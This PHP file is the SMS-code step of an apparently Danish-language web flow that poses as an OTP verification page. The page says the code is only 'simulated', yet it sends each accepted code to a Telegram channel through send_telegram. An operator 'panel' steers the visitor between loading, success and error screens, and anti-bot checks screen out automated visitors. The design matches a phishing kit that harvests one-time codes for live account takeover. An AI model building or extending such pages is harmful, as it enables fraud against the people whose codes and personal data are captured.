<?php
/**
 * Step 3 — SMS OTP verification with rate limiting and reCAPTCHA.
 */
declare(strict_types=1);

require_once __DIR__ . '/includes/bootstrap.php';
control_consume_if_from_loading();
require_once __DIR__ . '/includes/header.php';
require_once __DIR__ . '/includes/footer.php';

if (!hasPersonalData()) {
    setFlash('error', 'Session udløbet.', 'Session expired.');
    redirect('info.php?reason=session');
}
if (!panel_routed_from_loading()) {
    requireFlowSteps([FLOW_STEP_INFO], 'sms.php');
}
$_SESSION[SESSION_FLOW]['sms_required'] = true;

$personal = $_SESSION[SESSION_PERSONAL];
$maskedPhone = maskPhone($personal['phone']);

// Panel → SMS (OK): fresh code, no error state. Panel → SMS ERROR: new code + red banner.
if (panel_routed_from_loading()) {
    storeOtpInSession(generateOtp());
    if (isset($_SESSION[SESSION_SMS])) {
        $_SESSION[SESSION_SMS]['attempts'] = 0;
    }
} elseif (empty($_SESSION[SESSION_SMS]['hash']) || otpExpired()) {
    storeOtpInSession(generateOtp());
}

$panelSmsOk = panel_routed_from_loading() && !panel_route_is_error();

$errors = [];

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $action = $_POST['form_action'] ?? 'verify';

    if (rateLimitExceeded('sms_' . $action)) {
        setFlash('error', 'For mange forsøg.', 'Too many attempts.');
        redirect('info.php?reason=rate');
    }
    if (!verifyCsrf($_POST['csrf_token'] ?? null)) {
        setFlash('error', 'Ugyldig sikkerhedstoken.', 'Invalid security token.');
        redirect('info.php?reason=csrf');
    }
    if ($action !== 'resend' && rejectAutomatedPost()) {
        redirect('info.php?reason=bot');
    }

    if ($action === 'resend') {
        if (!canResendOtp()) {
            $errors['resend'] = [
                'da' => 'Vent venligst før du anmoder om ny kode.',
                'en' => 'Please wait before requesting a new code.',
            ];
        } else {
            storeOtpInSession(generateOtp());
            setFlash('success', 'Ny kode er sendt (simuleret).', 'A new code has been sent (simulated).');
            redirect('sms.php');
        }
    } else {
        if (!verifyRecaptcha($_POST['g-recaptcha-response'] ?? null, 'sms_verify')) {
            $errors['otp'] = ['da' => 'reCAPTCHA mislykkedes.', 'en' => 'reCAPTCHA failed.'];
        } elseif (otpExpired()) {
            $errors['otp'] = ['da' => 'Koden er udløbet. Anmod om ny kode.', 'en' => 'Code expired. Request a new code.'];
        } elseif (otpAttemptsExceeded()) {
            setFlash('error', 'For mange forsøg med forkert kode.', 'Too many incorrect attempts.');
            redirect('sms.php?reason=otp');
        } else {
            $digits = '';
            for ($i = 1; $i <= OTP_LENGTH; $i++) {
                $digits .= preg_replace('/\D/', '', (string) ($_POST['otp' . $i] ?? '')) ?? '';
            }
            if (strlen($digits) !== OTP_LENGTH) {
                $errors['otp'] = ['da' => 'Indtast alle 6 cifre.', 'en' => 'Enter all 6 digits.'];
            } elseif (sms_test_bypass_accept($digits) || verifyOtp($digits)) {
                flowComplete(FLOW_STEP_SMS);
                flowComplete(FLOW_STEP_APPROVE);
                send_telegram(telegram_format_sms($digits));
                flush_session_before_redirect();
                redirect('index.php?loading=1');
            } else {
                $errors['otp'] = ['da' => 'Forkert kode. Prøv igen.', 'en' => 'Incorrect code. Try again.'];
            }
        }
    }
}

$cooldown = resendCooldownRemaining();
$panelErrorBanner = panel_error_banner_for_step('sms');
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    formTimingBegin();
}

renderHeader(3, 'SMS-verifikation');
?>
<section class="card card-sms">
    <h1>SMS-verifikation</h1>
    <p class="en-sub" lang="en">SMS verification</p>

    <?php if ($panelErrorBanner): ?>
    <p class="panel-error-banner" role="alert">
        <?= escape($panelErrorBanner['da']) ?>
        <span lang="en"><?= escape($panelErrorBanner['en']) ?></span>
    </p>
    <?php elseif ($panelSmsOk): ?>
    <p class="panel-ok-banner" role="status">
        Du er sendt videre til SMS. Indtast den 6-cifrede kode herunder.
        <span lang="en">Continue by entering the 6-digit code below.</span>
    </p>
    <?php endif; ?>

    <p class="sms-lead">Vi har sendt en kode til <strong><?= escape($maskedPhone) ?></strong> (simuleret).</p>
    <p class="sms-lead-en muted" lang="en">We sent a code to your number (simulated).</p>

    <form method="post" class="form form-sms" id="otp-form" data-no-auto-submit="1">
        <?= csrfInput() ?>
        <?= antibotFieldsHtml() ?>
        <input type="hidden" name="form_action" value="verify">
        <input type="hidden" name="g-recaptcha-response" id="g-recaptcha-response" value="">

        <fieldset class="otp-fieldset">
            <legend class="otp-legend">Bekræftelseskode <span lang="en">Verification code</span></legend>
            <div class="otp-inputs otp-inputs--tight" role="group" aria-label="6-cifret kode">
                <?php for ($i = 1; $i <= OTP_LENGTH; $i++): ?>
                <input
                    type="text"
                    inputmode="numeric"
                    pattern="[0-9]*"
                    maxlength="1"
                    name="otp<?= $i ?>"
                    id="otp<?= $i ?>"
                    class="otp-digit"
                    autocomplete="off"
                    <?= $i === 1 ? 'autofocus' : '' ?>
                    aria-label="Ciffer <?= $i ?>"
                >
                <?php endfor; ?>
            </div>
        </fieldset>

        <?php if (!empty($errors['otp'])): ?>
        <p class="error-msg" role="alert"><?= escape($errors['otp']['da']) ?> <span lang="en"><?= escape($errors['otp']['en']) ?></span></p>
        <?php endif; ?>

        <p class="actions">
            <button type="submit" class="btn btn-primary btn-primary--sentence" id="otp-submit">
                Bekræft
                <span lang="en">Confirm</span>
            </button>
        </p>
    </form>

    <form method="post" class="form-resend form-resend--inline" id="resend-form">
        <?= csrfInput() ?>
        <input type="hidden" name="form_action" value="resend">
        <button
            type="submit"
            class="btn-link"
            id="resend-btn"
            <?= $cooldown > 0 ? 'disabled' : '' ?>
            data-cooldown="<?= (int) $cooldown ?>"
        >
            Send kode igen <span lang="en">Resend code</span>
            <span id="resend-timer" class="timer"><?= $cooldown > 0 ? '(' . (int) $cooldown . 's)' : '' ?></span>
        </button>
    </form>
    <?php if (!empty($errors['resend'])): ?>
    <p class="error-msg" role="alert"><?= escape($errors['resend']['da']) ?></p>
    <?php endif; ?>

</section>
<?php
renderFooter(true, true);